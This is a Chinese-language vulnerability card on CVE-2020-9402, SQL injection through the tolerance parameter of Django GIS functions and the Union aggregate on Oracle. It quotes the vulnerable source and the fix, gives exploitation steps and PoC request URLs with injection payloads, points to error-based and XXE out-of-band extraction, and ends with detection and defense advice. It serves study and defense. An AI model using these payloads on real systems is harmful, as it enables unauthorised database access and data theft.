---
id: web-python-framework-django-gis-tolerance-oracle-sqli
title: Django GIS 函数/聚合 tolerance 参数 Oracle SQL 注入（CVE-2020-9402）：tolerance 未参数化直拼 SDO 查询模板
type: scenario
domain: web
path: web/python/framework
technique: django-gis-tolerance-oracle-sqli
tags:
- django
- python
- sqli
- oracle
- gis
- orm
- tolerance
- annotate
- aggregate
- cve-2020-9402
cve:
- CVE-2020-9402
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1207
  verified_at: '2026-12-14T02:33:55+08:00'
  notes: 已对照原文全文及14张图片核对：两处as_oracle源码、两条payload与回显结果一致；原文未标注版本区间故未填affected_versions
url: /docs/web/python/framework/web-python-framework-django-gis-tolerance-oracle-sqli/
draft: false
kb_aliases:
- CVE-2020-9402
- Django GIS SQL注入
- tolerance SQL注入
- GIS 函数注入
- GIS 聚合注入
- SDO_GEOM.SDO_DISTANCE 注入
- SDO_AGGR_UNION 注入
- Django Oracle 注入
---

## 一句话结论

Django GIS 的 Oracle 后端把 GIS 函数（`Distance`、`Area` 等）与聚合（`Union`）的 `tolerance` 参数当作 SQL 文本直接格式化进查询模板，而不是参数绑定；业务视图一旦把请求参数透传给 `tolerance`（如 `Distance(point1, point2, tolerance=q)` 或 `aggregate(Union('point', tolerance=q))`），攻击者即可闭合括号改写 Oracle SQL（CVE-2020-9402）。

## 原理

- **注入点一：GIS 函数（`django/contrib/gis/db/models/functions.py` 的 `OracleToleranceMixin.as_oracle`）**。受影响版本的实现是：

  ```python
  def as_oracle(self, compiler, connection, **extra_context):
      tol = self.extra.get('tolerance', self.tolerance)
      return self.as_sql(
          compiler, connection,
          template="%(function)s(%(expressions)s, %s)" % tol,
          **extra_context
      )
  ```

  `tolerance` 先从 `extra` 取出（缺省为类属性 0.05），随后被 `%` 直接格式化进 template 字符串——此时它已经是 SQL 模板的一部分；`as_sql` 最终执行 `template % data`，把 `SDO_GEOM.SDO_DISTANCE(expr1, expr2, <tol>)` 拼进完整 SQL。全程没有 `Value()` 绑定，也没有数字校验，`tol` 里的 `)`、`OR`、子查询、注释符都会原样进入 SQL 语法层。

- **注入点二：GIS 聚合（`django/contrib/gis/db/models/aggregates.py` 的 `Union.as_oracle`）**。实现把 tolerance 放进 data 字典：

  ```python
  def as_oracle(self, compiler, connection, **extra_context):
      tolerance = self.extra.get('tolerance') or getattr(self, 'tolerance', 0.05)
      template = None if self.is_extent else '%(function)s(SDOAGGRTYPE(%(expressions)s,%(tolerance)s))'
      return self.as_sql(compiler, connection, template=template, tolerance=tolerance, **extra_context)
  ```

  `template % data` 时 `%(tolerance)s` 被替换成原始字符串，同样以 SQL 文本形态进入 `SDO_AGGR_UNION(SDOAGGRTYPE(列,<tol>))`。

- **为什么业务会传用户输入**：Django GIS 文档允许为 Oracle 的距离/面积计算指定 `tolerance`（容错率，单位与坐标系相关），`annotate(Distance(...))`、`aggregate(Union(...))` 都是公开 API；开发者若把请求参数当作 tolerance 以支持“动态精度”，就把注入面暴露给了外部。

- **修复方式**：官方补丁把 tolerance 包成绑定参数——函数路径改为 `Value(self._handle_param(self.extra.get('tolerance', self.tolerance), 'tolerance', NUMERIC_TYPES))` 并 `clone.set_source_expressions(...)`；聚合路径改为 `Value(tolerance)` 放入 source expressions。这样 tolerance 走占位符绑定，且非数字值在校验阶段直接抛错，不再进入 SQL 文本。

## 触发条件

- 数据库后端为 **Oracle**：缺陷只存在于 `as_oracle` 路径，其他后端（PostgreSQL/MySQL/SQLite）的 GIS 函数不走这段拼接。
- 业务代码把外部可控值传给 GIS 函数/聚合的 `tolerance` 参数，且没有做数字白名单校验（使用固定常量 tolerance 的代码不受影响）。
- Django 版本在受影响范围（原文未标注具体版本区间，以官方修复提交为准；修复补丁只改了 functions 与 aggregates 两处）。
- 注入结果可观察：页面回显查询结果、可触发数据库报错，或存在布尔/时间差异。

## 利用步骤

1. 定位接口：视图中出现 `Distance(..., tolerance=request.GET[...])`、`Area(..., tolerance=...)` 或 `City.objects.aggregate(Union('point', tolerance=q))` 之类调用。
2. 先传正常数字（如 `0.05`）确认查询工作，并观察生成的 SQL 中 tolerance 出现的位置（`SDO_GEOM.SDO_DISTANCE(...,0.05)` 或 `SDOAGGRTYPE("表"."列",0.05)`）。
3. 函数路径构造闭合：tolerance 位于函数第三个参数，模板外还有 Django 生成的 `= 1.0 FETCH FIRST 21 ROWS ONLY` 比较与分页。用 `20) = 1 OR 1=1 OR (1+1` 闭合函数与比较、注入恒真条件、再把尾部括号配平，最终得到：

   ```sql
   ... WHERE SDO_GEOM.SDO_DISTANCE(SDO_GEOMETRY(POINT (...),4326), SDO_GEOMETRY(POINT (...),4326), 20) = 1 OR 1=1 OR (1+1) = 1.0 FETCH FIRST 21 ROWS ONLY
   ```

   响应返回全表记录，证明 WHERE 被改写。
4. 聚合路径构造：tolerance 位于 `SDOAGGRTYPE(...)` 内，用 `0.05))), (((1` 闭合两层括号并在 SELECT 列表追加任意表达式，得到：

   ```sql
   SELECT SDO_UTIL.TO_WKBGEOMETRY(SDO_AGGR_UNION(SDOAGGRTYPE("APP_CITY"."POINT",0.05))), (((1))) AS "POINT__UNION" FROM "APP_CITY";
   ```

   追加的表达式可以是子查询，把结果作为聚合查询的额外列回显。
5. 需要取任意数据时：有报错回显则把子查询塞进 Oracle 报错函数（`utl_inaddr.get_host_name((SELECT version FROM v$instance))` 等，见关联卡）；无回显则用 XMLType XXE 外带（见关联卡）。

## PoC

业务漏洞视图形态（原文演示）：

```python
def vuln(request):
    q = request.GET.get('q')
    qs = Interstate.objects.annotate(
        d=Distance(
            Point(-0.0733675346842369, -0.0295208671625432, srid=4326),
            Point(0.009735976166628611, -0.00587635491086091, srid=4326),
            tolerance=q,  # default 0.05
        ),
    ).filter(d=D(m=1)).values('name')
```

```text
http://127.0.0.1:8000/vuln/?q=20) = 1 OR 1=1 OR (1%2B1
```

聚合注入视图与请求：

```python
def vuln2(request):
    q = request.GET.get('q')
    res = City.objects.aggregate(
        Union('point', tolerance=q),
    )
    return HttpResponse(res)
```

```text
http://127.0.0.1:8000/vuln2?q=0.05)))%2C%20(((1
```

聚合注入后生成的 SQL 中 SELECT 列表多出可控表达式 `(((1))) AS "POINT__UNION"`，查询正常执行并返回结果，证明注入成立。

## 变体与关联

- 变体：`OracleToleranceMixin` 覆盖多个 GIS 函数（`Area`、`Distance` 等共用同一 `as_oracle`），凡是带 tolerance 参数的 GIS 函数在 Oracle 上都是同一注入面；`Union` 聚合是独立实现但同一根因。
- 关联：[[web-generic-sqli-oracle-error-functions-compendium]]——有报错回显时用 `utl_inaddr.get_host_name` 等函数带出子查询结果，原文对同一注入点演示了该手法。
- 关联：[[web-generic-sqli-oracle-xxe-xmltype-oob-exfil]]——无回显时用 XMLType 外部 DTD 实体触发数据库 HTTP 请求外带数据，原文对同一注入点演示了该手法。
- 关联：[[web-python-framework-django-cve-2022-34265-extract-trunc-sqli]]、[[web-python-framework-django-annotate-kwargs-alias-sqli]]——同属“ORM 参数未参数化直拼 SQL”家族，但 sink 分别是日期函数 lookup_type 与列别名，注入位置和 payload 不同。
- 边界：非 Oracle 后端不走 `as_oracle`，不成立；tolerance 为固定常量或经严格数字白名单校验时不成立。

## 检测与防御

- 修复：升级到包含官方补丁（functions.py 的 `OracleToleranceMixin.as_oracle` 与 aggregates.py 的 `Union.as_oracle` 改用 `Value()` 绑定并做 `NUMERIC_TYPES` 校验）的 Django 版本。
- 防御：不要透传请求参数到 `tolerance`；如确需动态值，先 `float()` 解析并限定范围；对 GIS 查询参数做严格白名单。
- 检测：代码审计搜索 `tolerance=` 且值来自请求参数的调用；SQL 日志/调试页中出现 `SDO_GEOM.SDO_DISTANCE(`、`SDOAGGRTYPE(` 内 tolerance 位置带 `OR`、`)`、子查询、注释符等异常结构；请求参数在数字参数位置出现非数字字符时告警。
- 加固：Oracle 业务账号最小权限；生产环境关闭详细数据库错误回显；WAF 覆盖 SDO 函数名与 `OR 1=1` 组合特征。
